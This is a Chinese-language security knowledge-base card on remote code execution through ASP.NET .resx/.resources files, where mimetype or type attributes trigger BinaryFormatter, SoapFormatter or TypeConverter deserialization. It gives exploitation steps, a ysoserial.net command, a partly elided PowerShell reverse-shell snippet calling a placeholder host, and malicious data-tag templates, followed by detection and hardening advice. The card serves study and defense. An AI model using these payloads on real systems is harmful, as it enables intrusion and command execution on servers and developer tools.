---
id: web-dotnet-deser-resx-resource-mimetype-binaryformatter-typeconverter-rce
title: ASP.NET .resx/.resources 资源文件反序列化：data 标签 mimetype 触发 BinaryFormatter/SoapFormatter，type 属性触发 TypeConverter 任意类型转换
type: scenario
domain: web
path: web/dotnet/deserialization
technique: resx-resource-mimetype-binaryformatter-typeconverter-rce
tags:
- dotnet
- aspnet
- deserialization
- binaryformatter
- soapformatter
- typeconverter
- resx
- resources
- rce
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1357
  verified_at: '2026-12-17T10:51:34+08:00'
  notes: 已对照原文全文核对：mimetype 为空或三种 base64 类型走 BinaryFormatter、两种 soap 类型走 SoapFormatter、type 属性走 TypeConverter（byte[] 与 string 两种 CanConvertFrom 条件及 mscorlib/System.Byte[] 限制）、ysoserial.net TypeConfuseDelegate base64 PoC、CVE-2018-8172/CVE-2018-8300 补丁与 MOTW/System.Resources 安全说明均与原文一致；原文无图片（仅外链图）。已移除正文中的来源机构署名（出处只留 verify.json）；cve 留空合理（原文编号为 SharePoint/Visual Studio 等产品补丁背景，非本卡单一 CVE）；原文未给受影响版本区间（仅称任何接受用户资源文件的 ASP.NET 程序可能受影响），affected_versions 保持省略；domain=web 与 path 首段一致；无 CTF 名/URL/文章 ID；未在本机复现 PoC。
url: /docs/web/dotnet/deserialization/web-dotnet-deser-resx-resource-mimetype-binaryformatter-typeconverter-rce/
draft: false
kb_aliases:
- .resx 反序列化
- ResXResourceReader 反序列化
- resources 资源文件 RCE
- mimetype application/x-microsoft.net.object.binary.base64
- SoapFormatter 资源文件
- TypeConverter 资源文件
- ysoserial.net resx
---

## 一句话结论

`.resx`（XML）与编译后的 `.resources` 资源文件可以内嵌序列化对象：System.Resources 读取器（`ResXResourceReader` 等）按 `<data>` 标签的 `mimetype` 属性选择 BinaryFormatter / SoapFormatter 反序列化 Base64 编码的 value，或按 `type` 属性调用 `TypeConverter.ConvertFrom` 实例化任意类型；因此任何读取、编译或反编译用户可控资源文件的 ASP.NET 程序、SharePoint、Visual Studio、resgen 等，只要处理恶意 `.resx/.resources` 就会触发对象反序列化，配合 ysoserial.net 的 BinaryFormatter gadget 即可命令执行。

## 原理

- **资源文件的双重形态**：`.resx` 是基于 XML 的资源格式，编译后成为二进制 `.resources` 扩展名；原始资料明确说明资源支持 `BinaryFormatter`、`SoapFormatter` 和 `TypeConverters`，三者都可被利用来在加载资源时反序列化/加载外部对象。
- **mimetype → BinaryFormatter**：data（或 metadata）标记的 `mimetype` 为空值，或为下列之一时，用 `System.Runtime.Serialization.Formatters.Binary.BinaryFormatter` 反序列化 value 的 Base64 内容：
  - `application/x-microsoft.net.object.binary.base64`
  - `text/microsoft-urt/psuedoml-serialized/base64`
  - `text/microsoft-urt/binary-serialized/base64`
- **mimetype → SoapFormatter**：`mimetype` 为 `application/x-microsoft.net.object.soap.base64` 或 `text/microsoft-urt/soap-serialized/base64` 时用 `SoapFormatter` 反序列化（System.Web 不直接用它，但把资源文件上传到 ASP.NET 应用资源目录同样可触发）。
- **type → TypeConverter**：`ResXResourceReader` 会依据 `type` 属性（全限定程序集名）查找并调用类型转换器的 `ConvertFrom`：
  - `mimetype="application/x-microsoft.net.object.bytearray.base64"` 时，找一个 `CanConvertFrom(byte[])` 的类型转换器并对其 `ConvertFrom` 字节数组；
  - `mimetype` 缺失、`type` 非空且不含 `System.Byte[]`、`mscorlib` 字样时，找一个 `CanConvertFrom(string)` 的类型转换器；
  - 攻击者只需找到 classpath 中「`ConvertFrom` 会实例化/执行代码」的现成类型即可完成利用。
- **为什么成立**：资源文件格式本身承载「对象类型 + 序列化负载」，读取器无法在解析前知道对象类型，因而无法靠类型过滤阻止任意对象反序列化——即使一个 formatter 被禁用，还有 SoapFormatter 或 TypeConverter 作为替代路径。
- **补丁与现状**：2018 年 1 月研究者向微软报告，2018 年 7 月微软为 SharePoint、Visual Studio 等产品发布补丁（原文提及 CVE-2018-8172、CVE-2018-8300），并更新了 `System.Resources`（ResourceManager/ResourceReader/ResourceSet）MSDN 安全说明；但 System.Resources 的方法本身未改，任何接受用户提供资源文件的 ASP.NET 程序仍可能受影响。补丁后 Visual Studio 不直接打开带 MOTW 的 .resx/.resources，resgen.exe 遇 MOTW 报错、winres.exe 总是警告——但从压缩包解出或由 IE/Edge 以外浏览器下载的文件可能没有 MOTW。

## 触发条件

- 目标程序、服务或工具会读取/编译/反编译攻击者可控的 `.resx` 或 `.resources`（如 ASP.NET 资源目录、文件上传、协作平台导入、客户端工具打开资源文件）。
- 目标 .NET 环境允许对应 formatter（.NET Framework 下 BinaryFormatter 默认可用；SoapFormatter 需 `System.Runtime.Serialization.Formatters.Soap` 在 classpath；TypeConverter 路径依赖 classpath 存在可利用的类型）。
- 目标 classpath 有可用反序列化 gadget（ysoserial.net 支持的 TypeConfuseDelegate 等）。
- 利用的是「资源文件中的序列化对象」而不是纯字符串；只读字符串的安全解析实现不受影响。

## 利用步骤

1. 用 ysoserial.net 生成 BinaryFormatter payload（如 TypeConfuseDelegate gadget 执行 PowerShell 反弹/命令），输出 base64：
   `ysoserial.exe -f BinaryFormatter -g TypeConfuseDelegate -o base64 -c "powershell.exe -encodedCommand ..."`
2. 在正常 .resx 头部后插入恶意 data 标签，`mimetype="application/x-microsoft.net.object.binary.base64"`，value 填上一步的 base64（不带方括号）。
3. 让目标处理该资源文件：上传到 ASP.NET 的 `App_LocalResources` 目录并请求对应页面（见关联卡），或让客户端工具/服务端功能读取它。
4. 读取器反序列化 value 时触发 gadget → 命令执行；验证成功后可替换为实际命令。
5. 备选路径：换 SoapFormatter 对应 mimetype；或用 `type` 属性指向带危险 `ConvertFrom` 的类型（byte[] / string 两种 CanConvertFrom 条件）。

## PoC

生成 payload（原文 PowerShell 反弹命令）：

```powershell
$command = '$client = New-Object System.Net.Sockets.TCPClient("remote_IP_here", remote_PORT_here); ... $client.Close()'
$bytes = [System.Text.Encoding]::Unicode.GetBytes($command)
$encodedCommand = [Convert]::ToBase64String($bytes)
./ysoserial.exe -f BinaryFormatter -g TypeConfuseDelegate -o base64 -c "powershell.exe -encodedCommand $encodedCommand"
```

放入资源文件：

```xml
<data name="test1_BinaryFormatter" mimetype="application/x-microsoft.net.object.binary.base64">
<value>BinaryFormatter payload goes here without the square brackets</value>
</data>
```

TypeConverter 变体（原文示例）：

```xml
<data name="test1" mimetype="application/x-microsoft.net.object.bytearray.base64" type="A Fully Qualified Assembly Name Here"><value>Base64 ByteArray Payload Here</value></data>
```

```xml
<data name="test1" type="A Fully Qualified Assembly Name Here">
<value>String Payload Here</value>
</data>
```

## 变体与关联

- 同入口文件格式的其它 sink：[[web-dotnet-deser-resx-resxfileref-unc-smb-hash-file-enum-remote-resource]]（`type="System.Resources.ResXFileRef"` 引用 UNC/外部文件，SMB 哈希劫持/文件枚举/远程 .resx 绕过）。
- 服务器侧投递与触发：[[web-dotnet-deser-iis-upload-resx-app-localresources-aspx-trigger-rce]]（上传 .resx 到 App_LocalResources → 请求任意 .aspx 触发资源处理）。
- 关联：[[web-dotnet-deser-sharepoint-webpart-typeconverter-cve-2020-0932]]（SharePoint WebPart 经 TypeConverter 实例化任意类型 + ResXFileRef 加载远程 .resources + ResourceSet 触发 BinaryFormatter）。
- 边界：目标只把资源文件当纯字符串解析（不处理 mimetype/type、不处理 DTD）、或禁用 BinaryFormatter/SoapFormatter 且无可用 TypeConverter 时，该链不成立；带 MOTW 的文件在补丁后的工具中会被拦截。

## 检测与防御

- 原则：不要信任任何资源文件；只读字符串值时用简单 XML 解析器直接取 value，不处理 DTD，不启用 BinaryFormatter/SoapFormatter/TypeConverter/ResXFileRef 语义。
- 上传/导入侧：白名单校验，排除 `.resx`、`.resources`；上传目录禁用 ASP.NET 处理程序（见关联卡）。
- 检测：资源文件中出现 `mimetype` 为 base64 序列化类型或 `type` 为全限定程序集名（尤其 System.Resources.ResXFileRef / 自定义 TypeConverter）时告警；.NET 进程中 BinaryFormatter 反序列化异常/可疑外连。
- 加固：打齐微软 2018-07 及后续补丁；升级 .NET 版本并对非必要场景禁用 BinaryFormatter；对资源文件来源做签名/来源校验。
